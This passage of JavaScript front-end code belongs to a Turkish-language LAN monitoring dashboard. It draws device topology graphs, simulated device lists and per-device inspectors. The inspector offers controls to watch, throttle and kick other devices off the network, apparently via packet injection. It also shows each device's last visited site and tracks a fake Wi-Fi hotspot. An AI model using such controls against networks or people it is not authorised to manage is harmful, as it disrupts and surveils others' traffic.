    if (!res.ok) alert("Hata: " + res.msg);
    else update();
  } catch (e) {
    showToast("İstek hatası: " + e.message, "err");
  }
}

function drawChart(id, series, maxPoints = 300, leftLabel = "5 dk önce") {
  const c = $(id);
  if (!c || !c.clientWidth) return;
  const w = c.clientWidth, h = c.clientHeight, dpr = window.devicePixelRatio || 1;
  c.width = w * dpr; c.height = h * dpr;
  const ctx = c.getContext("2d");
  ctx.setTransform(dpr, 0, 0, dpr, 0, 0);
  ctx.clearRect(0, 0, w, h);

  let max = 0;
  series.forEach(s => s.data.forEach(v => { if (v != null && v > max) max = v; }));
  max = max <= 0 ? 1 : max * 1.15;

  const L = 48, T = 10, B = 20, pw = w - L - 10, ph = h - T - B;
  ctx.font = "11px Inter, sans-serif";
  ctx.fillStyle = "#64748b";
  ctx.strokeStyle = "#1b263b";
  ctx.lineWidth = 1;

  for (let i = 0; i <= 4; i++) {
    const y = T + ph * i / 4;
    ctx.beginPath(); ctx.moveTo(L, y); ctx.lineTo(w - 10, y); ctx.stroke();
    ctx.fillText((max * (1 - i / 4)).toFixed(max < 10 ? 1 : 0), 4, y + 4);
  }
  ctx.fillText(leftLabel, L, h - 4);
  ctx.fillText("şimdi", w - 38, h - 4);

  series.forEach(s => {
    ctx.strokeStyle = s.color;
    ctx.lineWidth = 2.2;
    ctx.beginPath();
    let pen = false;
    const n = s.data.length;
    s.data.forEach((v, i) => {
      if (v == null) { pen = false; return; }
      const px = L + pw * (maxPoints - n + i) / Math.max(1, maxPoints - 1);
      const py = T + ph * (1 - v / max);
      if (!pen) { ctx.moveTo(px, py); pen = true; }
      else ctx.lineTo(px, py);
    });
    ctx.stroke();
  });
}

function escHtml(s) {
  return String(s == null ? "" : s)
    .replace(/&/g, "&amp;")
    .replace(/</g, "&lt;")
    .replace(/>/g, "&gt;")
    .replace(/"/g, "&quot;")
    .replace(/'/g, "&#39;");
}

const TOPO_PAGE_SIZE = 60;

const topoState = {
  layout: "cluster",       // "cluster" (Canlı Sinir Ağı) | "tree" | "matrix"
  frozen: false,           // true = görünüm/alan donduruldu (canlı yenileme bozmaz)
  frozenSnapshot: null,    // dondurulan görünümdeki cihaz/grup listesi
  focusedGroup: null,      // null = Tüm Ağ, string = kategori odak
  page: 0,
  sim500: false,
  simDevices: null,
  zoom: 1,
  panX: 0,
  panY: 0,
  dragging: false,
  dragMoved: false,
  dragStartX: 0,
  dragStartY: 0,
  hoveredId: null,
  selectedIp: null,
  lastInspectorSig: "",
  lastMatrixSig: "",
  lastGraphSig: "",
  collapsedMatrixGroups: new Set(),
  nodes: [],
  edges: [],
  pulses: [],
  animId: null,
  bound: false,
  autoFitted: false
};

function generateSim500Devices() {
  if (topoState.simDevices) return topoState.simDevices;
  const devs = [];
  const specs = [
    {cat: "Mobil Cihazlar", count: 260, types: ["iPhone / iPad", "Android Telefon", "Samsung Telefon"], vendors: ["Apple Inc.", "Samsung Electronics", "Xiaomi Communications", "Bilinmiyor"], prefix: "Mobile"},
    {cat: "Bilgisayarlar", count: 120, types: ["Windows Bilgisayar", "MacBook", "Dizüstü PC"], vendors: ["Intel Corporate", "Apple Inc.", "Dell Inc.", "Lenovo"], prefix: "DESKTOP"},
    {cat: "Ağ & AP", count: 35, types: ["Ruijie Ağ Cihazı", "TP-Link (Router/IoT)", "Ağ Cihazı"], vendors: ["Ruijie Networks", "TP-Link", "Zyxel Communications"], prefix: "RAP"},
    {cat: "Diğer / IoT", count: 78, types: ["IP Kamera", "Akıllı TV", "Yazıcı", "IoT Cihaz (ESP)"], vendors: ["Hikvision", "LG Electronics", "HP Inc.", "Espressif Inc."], prefix: "IOT"},
    {cat: "Sahte Wi-Fi", count: 6, types: ["iPhone / iPad", "Android Telefon"], vendors: ["Bilinmiyor"], prefix: "RogueClient", rogue: true}
  ];
  const ownIp = (appData && appData.own_ip) || "192.168.1.184";
  devs.push({
    ip: ownIp, mac: "9C-2F-9D-6E-CC-81", alias: "", vendor: "Intel Corporate",
    hostname: "Admin-PC", device_type: "Bu Bilgisayar (Admin)", display_name: "Admin-PC",
    ports: [135, 139, 445], ping_ms: 0.0, active: true, is_rogue_client: false,
    control_mode: "normal", rx_bytes: 48200000, tx_bytes: 12400000,
    down_kbps: 420.5, up_kbps: 85.2, current_app: "GitHub (github.com)"
  });

  let seq = 1;
  specs.forEach(sp => {
    for (let i = 0; i < sp.count; i++) {
      const sub = sp.rogue ? 137 : (1 + Math.floor(seq / 250));
      const host = sp.rogue ? (10 + i) : (2 + (seq % 250));
      const ip = `192.168.${sub}.${host}`;
      seq++;
      const active = (seq % 5 !== 0);
      let mode = "normal";
      if (seq % 67 === 0) mode = "block";
      else if (seq % 43 === 0) mode = "watch";
      else if (seq % 59 === 0) mode = "throttle";
      const dtype = sp.types[i % sp.types.length];
      const vendor = sp.vendors[i % sp.vendors.length];
      const name = `${sp.prefix}-${String(i + 1).padStart(3, "0")}`;
      const dk = active ? Number(((seq * 37) % 850).toFixed(1)) : 0;
      const uk = active ? Number(((seq * 13) % 180).toFixed(1)) : 0;
      devs.push({
        ip,
        mac: `AA-BB-${String(sub).padStart(2,"0")}-${String(host % 99).padStart(2,"0")}-${String((seq*7)%99).padStart(2,"0")}-${String((seq*11)%99).padStart(2,"0")}`,
        alias: "", vendor, hostname: name, device_type: dtype, display_name: name,
        ports: (seq % 4 === 0) ? [80, 443] : (seq % 3 === 0 ? [62078] : []),
        ping_ms: active ? (2 + (seq % 48)) : null,
        active, is_rogue_client: Boolean(sp.rogue),
        control_mode: mode,
        rx_bytes: active ? (seq * 185000) : 0,
        tx_bytes: active ? (seq * 42000) : 0,
        down_kbps: dk, up_kbps: uk,
        current_app: active ? (["YouTube (youtube.com)", "Instagram (instagram.com)", "WhatsApp (whatsapp.com)", "Google (google.com)", "-"][seq % 5]) : "-"
      });
    }
  });
  topoState.simDevices = devs;
  return devs;
}

function getTopoDevicesSource() {
  if (topoState.frozen && Array.isArray(topoState.frozenSnapshot)) return topoState.frozenSnapshot;
  if (topoState.sim500) return generateSim500Devices();
  return appData ? appData.devices : [];
}

function getCapturedAreaDevices() {
  if (topoState.frozen && Array.isArray(topoState.frozenSnapshot)) {
    return topoState.frozenSnapshot;
  }
  const onlyActive = $("topoOnlyActive") ? $("topoOnlyActive").checked : false;
  const q = ($("topoSearch") ? $("topoSearch").value : "").trim().toLowerCase();
  const brandFlt = $("topoBrandFilter") ? $("topoBrandFilter").value : "all";
  const source = getTopoDevicesSource();
  const gwIp = appData ? appData.gateway : "";
  const ownIp = appData ? appData.own_ip : "";

  return source.filter(d => {
    if (!d || !d.ip || d.ip === gwIp) return false;
    if (onlyActive && !(d.active || d.control_mode !== "normal" || d.ip === ownIp)) return false;
    if (!matchesBrandFilter(d, brandFlt)) return false;
    if (topoState.focusedGroup && getTopoCategory(d) !== topoState.focusedGroup) return false;
    if (q) {
      const hay = [d.ip, d.mac, d.display_name, d.vendor, d.device_type, d.hostname].join(" ").toLowerCase();
      if (!hay.includes(q)) return false;
    }
    return true;
  });
}

function toggleTopoFreeze() {
  const btn = $("topoFreezeBtn");
  if (!topoState.frozen) {
    const snap = getCapturedAreaDevices().map(d => ({...d}));
    topoState.frozen = true;
    topoState.frozenSnapshot = snap;
    if (btn) {
      btn.classList.add("active");
      btn.innerHTML = `${UI_ICONS.play} Alan Dondu (Aç)`;
    }
    showToast(`Alan donduruldu (${snap.length} cihaz yakalandı). Canlı analiz bu alanı bozmaz.`, "ok");
  } else {
    topoState.frozen = false;
    topoState.frozenSnapshot = null;
    if (btn) {
      btn.classList.remove("active");
      btn.innerHTML = `${UI_ICONS.pause} Alanı Dondur`;
    }
    showToast("Alan kilidi açıldı, canlı akışa dönüldü.", "info");
    drawTopology();
  }
}

async function scanTopoAreaDevices() {
  if (topoState.sim500) {
    showToast("500 Cihaz Önizleme modunda gerçek tarama başlatılmaz", "info");
    return;
  }
  const captured = getCapturedAreaDevices();
  const ips = [...new Set(captured.map(d => d.ip).filter(Boolean))];
  if (!ips.length) {
    showToast("Bu alanda taranacak cihaz bulunamadı", "err");
    return;
  }
  if (!topoState.frozen) {
    toggleTopoFreeze();
  }
  try {
    const r = await fetch("/api/session_audit/scan", {
      method: "POST",
      headers: {"Content-Type": "application/json"},
      body: JSON.stringify({target_ips: ips})
    });
    const res = await r.json().catch(() => ({}));
    showToast(res.msg || `${ips.length} cihaz taranıyor...`, res.ok !== false ? "ok" : "err");
    switchTab("audit");
  } catch (e) {
    showToast("Alan taraması başlatılamadı: " + e.message, "err");
  }
}


function toggleTopoSim500() {
  topoState.sim500 = !topoState.sim500;
  topoState.focusedGroup = null;
  topoState.page = 0;
  topoState.selectedIp = null;
  topoState.autoFitted = false;
  topoState.lastMatrixSig = "";
  topoState.lastInspectorSig = "";
  topoState.lastGraphSig = "";
  $("topoSimBtn").classList.toggle("active", topoState.sim500);
  $("topoSimBanner").style.display = topoState.sim500 ? "flex" : "none";
  drawTopology();
}

function extractBrandGroupName(d) {
  const s = `${d.device_type || ""} ${d.vendor || ""} ${d.hostname || ""}`.toLowerCase();
  const ports = d.ports || [];
  if (/macbook|mbp|mba|imac|mac-mini|macmini|mac-studio|macstudio|mac-pro|darwin|macos|mac-os/.test(s) || ports.includes(548)) {
    if (/macbook\s*pro|mbp/.test(s)) return "Apple · MacBook Pro";
    if (/macbook\s*air|mba/.test(s)) return "Apple · MacBook Air";
    if (/imac|mac-mini|macmini|mac-studio|macstudio|mac-pro/.test(s)) return "Apple · iMac / Mac";
    return "Apple · MacBook / Mac";
  }
  if (/iphone|ipad|apple|62078/.test(s) || ports.includes(62078)) {
    if (/iphone/.test(s)) return "Apple · iPhone";
    if (/ipad/.test(s)) return "Apple · iPad";
    return "Apple · iPhone / iPad";
  }
  if (/galaxy|samsung/.test(s)) return "Samsung";
  if (/redmi|poco|xiaomi|mi-/.test(s)) return "Xiaomi / POCO";
  if (/huawei|honor/.test(s)) return "Huawei / Honor";
  if (/oppo|vivo|realme|oneplus|pixel|android/.test(s)) return "Diğer Android";
  if (/thinkpad|ideapad|lenovo/.test(s)) return "Lenovo PC";
  if (/latitude|inspiron|dell/.test(s)) return "Dell PC";
  if (/probook|elitebook|pavilion|hewlett|hp/.test(s)) return "HP PC";
  if (/asus|msi|acer|surface|desktop-|win-|windows|3389/.test(s)) return "Windows / PC";
  if (/modem|router|access point|ağ cihazı|ruijie|zyxel|tp-link|ubiquiti|mikrotik|^rap\d/.test(s)) return "Ağ & AP";
  return d.device_type && d.device_type !== "Bilinmiyor" ? d.device_type : "Diğer / IoT";
}

function matchesBrandFilter(d, flt) {
  if (!flt || flt === "all") return true;
  const s = `${d.device_type || ""} ${d.vendor || ""} ${d.hostname || ""}`.toLowerCase();
  const ports = d.ports || [];
  if (flt === "apple") return /iphone|ipad|macbook|mbp|mba|imac|mac-mini|macmini|mac-studio|mac-pro|darwin|macos|apple/.test(s) || ports.includes(62078) || ports.includes(548);
  if (flt === "samsung") return /galaxy|samsung/.test(s);
  if (flt === "xiaomi") return /redmi|poco|xiaomi|mi-/.test(s);
  if (flt === "android") return /huawei|honor|oppo|vivo|realme|oneplus|pixel|android/.test(s) && !/galaxy|samsung|redmi|poco|xiaomi/.test(s);
  if (flt === "windows") return /windows|desktop-|win-|thinkpad|ideapad|lenovo|latitude|inspiron|dell|probook|elitebook|pavilion|hewlett|asus|msi|acer|surface/.test(s) || ports.includes(445) || ports.includes(3389);
  if (flt === "network") return /modem|router|access point|ağ cihazı|ruijie|zyxel|tp-link|ubiquiti|mikrotik/.test(s);
  if (flt === "iot") return /kamera|yazıcı|chromecast|tv|xbox|playstation|iot|tuya|esp/.test(s) || ports.includes(554) || ports.includes(9100);
  return true;
}

function getTopoCategory(d) {
  const ownIp = appData ? appData.own_ip : "";
  if (d.ip === ownIp) return "Yönetici (Bu PC)";
  if (d.is_rogue_client) return "Sanal Hotspot / AP";
  const byBrand = $("topoGroupByBrand") && $("topoGroupByBrand").checked;
  if (byBrand) return extractBrandGroupName(d);
  const s = `${d.device_type || ""} ${d.vendor || ""} ${d.hostname || ""}`.toLowerCase();
  if (/macbook|mbp|mba|imac|mac-mini|macmini|mac-studio|darwin|macos|mac-os|laptop|notebook|desktop-|win-|windows|pc|bilgisayar|intel|realtek|lenovo|dell|asus|msi|acer/.test(s)) return "Bilgisayarlar";
  if (/iphone|ipad|android|mobil|telefon|tablet|galaxy|redmi|xiaomi|huawei|oppo|vivo|oneplus|pixel/.test(s)) return "Mobil Cihazlar";
  if (/apple/.test(s) && !/62078/.test((d.ports || []).join(","))) return "Bilgisayarlar";
  if (/modem|router|access point|ağ cihazı|ruijie|zyxel|tp-link|ubiquiti|mikrotik|^rap\d/.test(s)) return "Ağ & AP";
  return "Diğer / IoT";
}

function setTopoLayout(mode) {
  topoState.layout = mode;
  $("topoModeCluster").classList.toggle("active", mode === "cluster");
  $("topoModeTree").classList.toggle("active", mode === "tree");
  $("topoModeMatrix").classList.toggle("active", mode === "matrix");

  const isMatrix = mode === "matrix";
  $("topologyCanvas").style.display = isMatrix ? "none" : "block";
  $("topoZoomBar").style.display = isMatrix ? "none" : "flex";
  $("topoLabelToggleWrap").style.display = isMatrix ? "none" : "flex";
  $("topoMatrix").classList.toggle("active", isMatrix);
  $("topoTooltip").style.display = "none";

  topoState.autoFitted = false;
  topoState.lastMatrixSig = "";
  topoState.lastGraphSig = "";
  drawTopology();
}

function setTopoFocusedGroup(groupName) {
  topoState.focusedGroup = groupName;
  topoState.page = 0;
  topoState.autoFitted = false;
  topoState.lastGraphSig = "";
  drawTopology();
}

function setTopoPage(p) {
  topoState.page = Math.max(0, p);
  topoState.autoFitted = false;
  topoState.lastGraphSig = "";
  drawTopology();
}

function onTopoFilterChange() {
  topoState.page = 0;
  topoState.autoFitted = false;
  topoState.lastMatrixSig = "";
  topoState.lastGraphSig = "";
  drawTopology();
}

function zoomTopo(factor) {
  topoState.zoom = Math.max(0.18, Math.min(4.2, topoState.zoom * factor));
  renderTopologyFrame();
}

function resetTopoView() {
  const c = $("topologyCanvas");
  if (!c || !topoState.nodes.length) {
    topoState.zoom = 1; topoState.panX = 0; topoState.panY = 0;
    return renderTopologyFrame();
  }
  let minX = Infinity, maxX = -Infinity, minY = Infinity, maxY = -Infinity;
  topoState.nodes.forEach(n => {
    const pad = n.kind === "group" ? 68 : 34;
    minX = Math.min(minX, n.x - pad); maxX = Math.max(maxX, n.x + pad);
    minY = Math.min(minY, n.y - pad); maxY = Math.max(maxY, n.y + pad);
  });
  const bw = Math.max(200, maxX - minX), bh = Math.max(200, maxY - minY);
  const w = c.clientWidth || 800, h = c.clientHeight || 590;
  topoState.zoom = Math.max(0.22, Math.min(1.25, Math.min((w - 64) / bw, (h - 82) / bh)));
  topoState.panX = -((minX + maxX) / 2) * topoState.zoom;
  topoState.panY = -((minY + maxY) / 2) * topoState.zoom + 12;
  topoState.autoFitted = true;
  renderTopologyFrame();
}

function bindTopoEvents() {
  if (topoState.bound) return;
  topoState.bound = true;
  const c = $("topologyCanvas");
  const tip = $("topoTooltip");

  const toWorld = (e) => {
    const r = c.getBoundingClientRect();
    const sx = e.clientX - r.left, sy = e.clientY - r.top;
    return {
      sx, sy,
      wx: (sx - c.clientWidth / 2 - topoState.panX) / topoState.zoom,
      wy: (sy - c.clientHeight / 2 - topoState.panY) / topoState.zoom
    };
  };

  const hitTest = (wx, wy) => {
    const minHit = 10 / Math.max(0.35, topoState.zoom);
    for (let i = topoState.nodes.length - 1; i >= 0; i--) {
      const n = topoState.nodes[i];
      const hr = Math.max(n.r + 4, minHit);
      const dx = wx - n.x, dy = wy - n.y;
      if (dx * dx + dy * dy <= hr * hr) return n;
    }
    return null;
  };

  c.addEventListener("wheel", (e) => {
    e.preventDefault();
    const {sx, sy} = toWorld(e);
    const factor = e.deltaY < 0 ? 1.16 : 0.86;
    const nextZoom = Math.max(0.18, Math.min(4.2, topoState.zoom * factor));
    const ratio = nextZoom / topoState.zoom;
    topoState.panX = sx - c.clientWidth / 2 - (sx - c.clientWidth / 2 - topoState.panX) * ratio;
    topoState.panY = sy - c.clientHeight / 2 - (sy - c.clientHeight / 2 - topoState.panY) * ratio;
    topoState.zoom = nextZoom;
    renderTopologyFrame();
  }, {passive: false});

  c.addEventListener("mousedown", (e) => {
    if (e.button !== 0) return;
    topoState.dragging = true;
    topoState.dragMoved = false;
    topoState.dragStartX = e.clientX - topoState.panX;
    topoState.dragStartY = e.clientY - topoState.panY;
    c.classList.add("grabbing");
  });

  window.addEventListener("mousemove", (e) => {
    if (topoState.dragging) {
      const nx = e.clientX - topoState.dragStartX;
      const ny = e.clientY - topoState.dragStartY;
      if (Math.hypot(nx - topoState.panX, ny - topoState.panY) > 4) topoState.dragMoved = true;
      topoState.panX = nx;
      topoState.panY = ny;
      tip.style.display = "none";
      renderTopologyFrame();
      return;
    }
    if (!$("tab-topology").classList.contains("active") || topoState.layout === "matrix") return;
    const r = c.getBoundingClientRect();
    if (e.clientX < r.left || e.clientX > r.right || e.clientY < r.top || e.clientY > r.bottom) {
      if (topoState.hoveredId) {
        topoState.hoveredId = null;
        tip.style.display = "none";
        renderTopologyFrame();
      }
      return;
    }
    const {sx, sy, wx, wy} = toWorld(e);
    const hit = hitTest(wx, wy);
    const newId = hit ? hit.id : null;
    c.style.cursor = hit ? "pointer" : "grab";
    if (hit) {
      tip.style.display = "block";
      tip.style.left = Math.max(10, Math.min(c.clientWidth - 250, sx + 14)) + "px";
      tip.style.top = Math.max(10, Math.min(c.clientHeight - 105, sy - 10)) + "px";
      if (hit.kind === "device") {
        const d = hit.dev;
        tip.innerHTML = `<div style="font-weight:700;color:var(--text)">${escHtml(d.display_name)}</div>
          <div class="mono c-cyan">${escHtml(d.ip)}</div>
          <div style="color:var(--muted);margin-top:2px">${escHtml(d.device_type)} · ${d.ping_ms != null ? d.ping_ms + " ms" : "Pasif"}</div>
          <div style="color:var(--green);font-size:10.5px;margin-top:2px">↓${d.down_kbps} / ↑${d.up_kbps} Kbps</div>`;
      } else if (hit.kind === "group") {
        tip.innerHTML = `<div style="font-weight:700;color:var(--cyan)">${escHtml(hit.label)}</div>
          <div style="color:var(--text);margin-top:2px">${hit.count} cihaz (${hit.activeCount} aktif)</div>
          <div style="color:var(--muted);font-size:10.5px;margin-top:3px">Sadece bu gruba odaklanmak için tıkla</div>`;
      } else {
        tip.innerHTML = `<div style="font-weight:700;color:var(--cyan)">Modem / Gateway</div>
          <div class="mono">${escHtml(hit.sub)}</div>
          <div style="color:var(--muted);font-size:10.5px;margin-top:2px">Tüm ağı görmek için tıkla</div>`;
      }
    } else {
      tip.style.display = "none";
    }
    if (newId !== topoState.hoveredId) {
      topoState.hoveredId = newId;
      renderTopologyFrame();
    }
  });

  window.addEventListener("mouseup", () => {
    if (!topoState.dragging) return;
    topoState.dragging = false;
    c.classList.remove("grabbing");
  });

  c.addEventListener("click", (e) => {
    if (topoState.dragMoved) return;
    const {wx, wy} = toWorld(e);
    const hit = hitTest(wx, wy);
    if (!hit) {
      topoState.selectedIp = null;
      topoState.lastInspectorSig = "";
      renderTopoInspector(true);
      renderTopologyFrame();
      return;
    }
    if (hit.kind === "group") {
      setTopoFocusedGroup(topoState.focusedGroup === hit.groupKey ? null : hit.groupKey);
    } else if (hit.kind === "device") {
      topoState.selectedIp = hit.dev.ip;
      renderTopoInspector(true);
      renderTopologyFrame();
    } else if (hit.kind === "gateway") {
      if (topoState.focusedGroup) {
        setTopoFocusedGroup(null);
      } else {
        topoState.selectedIp = (appData && appData.gateway) || "__gateway__";
        renderTopoInspector(true);
        renderTopologyFrame();
      }
    }
  });

  $("topoSearch").addEventListener("input", () => {
    topoState.page = 0;
    topoState.lastMatrixSig = "";
    topoState.lastGraphSig = "";
    drawTopology();
  });
}


function computeDevRttStats(d) {
  if (!d) return { last: null, avg: null, jitter: null, tier: "Bilinmiyor", badgeCls: "tag-off" };
  const lastVal = (d.ping_ms != null && !isNaN(Number(d.ping_ms))) ? Number(d.ping_ms) : null;
  const hist = Array.isArray(d.history) ? d.history : [];
  const pVals = hist.map(h => (h && h.ping != null && !isNaN(Number(h.ping))) ? Number(h.ping) : null).filter(v => v != null);
  if (lastVal != null && !pVals.length) pVals.push(lastVal);
  const avgVal = pVals.length ? Number((pVals.reduce((a, b) => a + b, 0) / pVals.length).toFixed(1)) : lastVal;
  const jitterVal = pVals.length > 1 ? Number((Math.max(...pVals) - Math.min(...pVals)).toFixed(1)) : (lastVal != null ? 0.0 : null);

  let tier = d.active ? "Yerel / Doğrudan Erişilebilir" : "Pasif / Uyku";
  let badgeCls = d.active ? "tag-on" : "tag-off";
  if (lastVal != null) {
    if (lastVal <= 15 && (jitterVal == null || jitterVal <= 10)) {
      tier = "Çok Hızlı / Düşük Gecikme";
      badgeCls = "tag-on";
    } else if (lastVal <= 60) {
      tier = "Orta Gecikme (AP/Yük)";
      badgeCls = "tag-watch";
    } else {
      tier = "Yüksek Gecikme / Dalgalı";
      badgeCls = "tag-rogue";
    }
  }
  return { last: lastVal, avg: avgVal, jitter: jitterVal, tier, badgeCls };
}

function getDevProximityZone(d) {
  if (!d || !appData) return "Yerel Ağ";
  if (d.ip === appData.own_ip) return "Ana Cihaz (Bu PC)";
  if (d.ip === appData.gateway) return "Modem / Ağ Geçidi";
  if (d.is_rogue_client) return (appData.fake_wifi && appData.fake_wifi.active) ? "Sahte Wi-Fi Ağı" : "Sanal Hotspot / AP";
  const subPrefix = (appData.network || "").split("/")[0].split(".").slice(0, 3).join(".");
  const ipPrefix = (d.ip || "").split(".").slice(0, 3).join(".");
  if (subPrefix && ipPrefix && subPrefix !== ipPrefix) return `Farklı Alt Ağ (${ipPrefix}.x)`;
  return `Ana Yerel Ağ (${appData.network || "LAN"})`;
}

function renderDevProximityCard(d) {
  const st = computeDevRttStats(d);
  const zone = getDevProximityZone(d);
  const lastTxt = st.last != null ? `${st.last} ms` : "Yanıt yok";
  const avgTxt = st.avg != null ? `${st.avg} ms` : "-";
  const jitTxt = st.jitter != null ? `${st.jitter} ms` : "-";
  return `
    <div style="margin-top:12px;padding:10px 12px;background:#080c17;border:1px solid var(--border);border-radius:10px">
      <div style="display:flex;justify-content:space-between;align-items:center;gap:8px;margin-bottom:6px">
        <span style="font-size:11.5px;font-weight:700;color:var(--text)">📡 Ağ Yakınlığı ve Gecikme (RTT)</span>
        <span class="tag ${st.badgeCls}">${escHtml(st.tier)}</span>
      </div>
      <div class="topo-kv"><span>Bölge / Segment</span><span class="mono c-cyan">${escHtml(zone)}</span></div>
      <div class="topo-kv"><span>Son / Ort. Ping</span><span class="mono">${escHtml(lastTxt)} / ${escHtml(avgTxt)}</span></div>
      <div class="topo-kv" style="border-bottom:none"><span>Dalgalanma (Jitter)</span><span class="mono">${escHtml(jitTxt)}</span></div>
      <div style="font-size:10.5px;color:var(--dim);margin-top:4px;line-height:1.35">Not: Ağ üzerinden kesin metre/oda mesafesi ölçülemez; bu değerler ağ gecikmesi ve segment yakınlığını gösterir.</div>
    </div>
  `;
}

function renderTopoInspector(force = false) {
  const box = $("topoInspector");
  if (!box || !appData) return;

  const source = getTopoDevicesSource();

  if (!topoState.selectedIp) {
    if (force || topoState.lastInspectorSig !== "empty") {
      topoState.lastInspectorSig = "empty";
      box.innerHTML = `<div class="empty-state" style="padding:44px 12px">
        <div class="es-icon">🧠</div>
        Detaylarını görmek ve doğrudan müdahale etmek için sinir ağından bir düğüme tıklayın.
      </div>`;
    }
    return;
  }

  const d = source.find(x => x.ip === topoState.selectedIp);
  if (!d) {
    if (topoState.selectedIp === appData.gateway || topoState.selectedIp === "__gateway__") {
      const gw = appData.ping.gateway || {};
      const activeCount = source.filter(x => x.active).length;
      const sig = `gw|${appData.gateway}|${gw.last}|${activeCount}|${source.length}`;
      if (!force && sig === topoState.lastInspectorSig) return;
      topoState.lastInspectorSig = sig;
      box.innerHTML = `
        <div style="display:flex;justify-content:space-between;align-items:flex-start;gap:8px">
          <div>
            <div style="font-size:15px;font-weight:700">Modem / Gateway</div>
            <div style="font-size:11.5px;color:var(--muted)">Yerel Ağ Merkezi</div>
          </div>
          <span class="tag tag-on">Merkez</span>
        </div>
        <div>
          <div class="topo-kv"><span>Gateway IP</span><span class="mono c-cyan">${escHtml(appData.gateway || "-")}</span></div>
          <div class="topo-kv"><span>Alt Ağ</span><span class="mono">${escHtml(appData.network)}</span></div>
          <div class="topo-kv"><span>Arayüz</span><span class="mono">${escHtml(appData.iface)}</span></div>
          <div class="topo-kv"><span>Modem Ping</span><span class="mono ${msCls(gw.last)}">${gw.last != null ? gw.last.toFixed(0) + " ms" : "-"}</span></div>
          <div class="topo-kv"><span>Aktif / Kayıtlı</span><span class="mono">${activeCount} / ${source.length}</span></div>
        </div>
      `;
    }
    return;
  }

  const sig = [
    topoState.sim500, d.ip, d.display_name, d.device_type, d.control_mode, d.active,
    d.ping_ms, d.down_kbps, d.up_kbps, d.rx_bytes, d.tx_bytes,
    d.current_app, (d.ports || []).join(","), appData.has_scapy
  ].join("|");
  if (!force && sig === topoState.lastInspectorSig) return;
  topoState.lastInspectorSig = sig;

  const tks = d.kick_status || {};
  const statusTag = d.control_mode === "block"
    ? (tks.verified
        ? '<span class="tag tag-blk">✓ Atıldı (Onaylı)</span>'
        : tks.status_label === "Atılıyor..."
          ? '<span class="tag tag-rogue">⏳ Atılıyor...</span>'
          : '<span class="tag tag-rogue">✕ Atılamadı</span>')
    : d.control_mode === "throttle" ? '<span class="tag tag-rogue">Hız Kısıtlı</span>'
    : d.control_mode === "watch" ? '<span class="tag tag-watch">İzlemede</span>'
    : d.active ? '<span class="tag tag-on">Aktif</span>'
    : '<span class="tag tag-off">Pasif</span>';

  box.innerHTML = `
    <div style="display:flex;justify-content:space-between;align-items:flex-start;gap:8px">
      <div>
        <div style="font-size:15px;font-weight:700">${escHtml(d.display_name)}</div>
        <div style="font-size:11.5px;color:var(--muted)">${escHtml(d.device_type)}</div>
      </div>
      ${statusTag}
    </div>
    <div>
      <div class="topo-kv"><span>IP Adresi</span><span class="mono c-cyan">${escHtml(d.ip)}</span></div>
      <div class="topo-kv"><span>MAC Adresi</span><span class="mono">${escHtml(d.mac)}</span></div>
      <div class="topo-kv"><span>Marka / Model / Tür</span><span class="c-cyan" style="font-weight:600">${escHtml(d.device_type)}</span></div>
      <div class="topo-kv"><span>Üretici (OUI)</span><span>${escHtml(d.vendor)}</span></div>
      ${d.os_hint ? `<div class="topo-kv"><span>OS İpucu (TTL)</span><span class="mono">${escHtml(d.os_hint)}</span></div>` : ""}
      <div class="topo-kv"><span>Gecikme (Ping)</span><span class="mono ${d.ping_ms != null ? msCls(d.ping_ms) : ""}">${d.ping_ms != null ? d.ping_ms + " ms" : "-"}</span></div>
      <div class="topo-kv"><span>Anlık Hız</span><span class="mono"><span class="c-green">↓${d.down_kbps}</span> / <span class="c-cyan">↑${d.up_kbps}</span> Kbps</span></div>
      <div class="topo-kv"><span>Toplam Veri</span><span class="mono">${fmtB((d.rx_bytes || 0) + (d.tx_bytes || 0))}</span></div>
      <div class="topo-kv"><span>Son Site</span><span style="color:var(--green)">${escHtml(d.current_app || "-")}</span></div>
    </div>
    <div>
      <div style="font-size:11px;color:var(--muted);margin-bottom:5px">Açık Portlar</div>
      <div>${(d.ports && d.ports.length) ? d.ports.map(p => `<span class="port-badge">${p}</span>`).join("") : '<span style="color:var(--dim);font-size:11.5px">Tespit edilmedi</span>'}</div>
    </div>
    ${renderDevProximityCard(d)}
    <div class="topo-actions-grid" id="topoActionBtns"></div>
  `;

  const act = $("topoActionBtns");
  if (topoState.sim500) {
    act.innerHTML = '<div style="grid-column:1/-1;font-size:11px;color:var(--amber);text-align:center;padding:6px;background:rgba(251,191,36,0.08);border-radius:7px">Önizleme modunda aksiyonlar pasiftir.</div>';
    return;
  }

  const mkBtn = (cls, text, onClick, disabled = false, fullSpan = false) => {
    const b = document.createElement("button");
    b.className = "btn " + cls;
    b.innerHTML = text;
    b.disabled = disabled;
    if (fullSpan) b.style.gridColumn = "1 / -1";
    b.onclick = onClick;
    act.appendChild(b);
  };

  mkBtn("btn-watch", `${UI_ICONS.target} Odak Panelini Aç`, () => openDeviceFocus(d.ip, d.mac, false), false, true);
  mkBtn("btn-ghost", `${UI_ICONS.search} Derin Tara`, () => scanDevicePorts(d.ip, d.mac));
  mkBtn("btn-ghost", `${UI_ICONS.edit} İsim`, () => editDeviceAlias(d.mac, d.alias || ""));
  mkBtn("btn-ghost", `${UI_ICONS.tag} Tür`, () => editDeviceType(d.mac, d.device_type || ""));

  if (d.ip !== appData.own_ip && d.ip !== appData.gateway) {
    mkBtn(
      "btn-watch" + (d.control_mode === "watch" ? " active" : ""),
      d.control_mode === "watch" ? `${UI_ICONS.stop} Durdur` : `${UI_ICONS.eye} İzle`,
      () => setDeviceMode(d.ip, d.mac, d.control_mode === "watch" ? "normal" : "watch"),
      !appData.has_scapy
    );
    mkBtn(
      "btn-amber" + (d.control_mode === "throttle" ? " active" : ""),
      d.control_mode === "throttle" ? `${UI_ICONS.check} Normal` : `${UI_ICONS.gauge} Yavaşlat`,
      () => setDeviceMode(d.ip, d.mac, d.control_mode === "throttle" ? "normal" : "throttle"),
      !appData.has_scapy
    );
    mkBtn(
      "btn-block" + (d.control_mode === "block" ? " active" : ""),
      d.control_mode === "block" ? `${UI_ICONS.check} Geri Al` : `${UI_ICONS.ban} Ağdan At`,
      () => setDeviceMode(d.ip, d.mac, d.control_mode === "block" ? "normal" : "block"),
      !appData.has_scapy
    );
    if (!d.active) {
      mkBtn("btn-ghost", `${UI_ICONS.zap} Uyandır (WoL)`, () => sendWol(d.mac), false, true);
    }
  }
}

function renderTopoBreadcrumb(groups, totalPages, totalInGroup) {
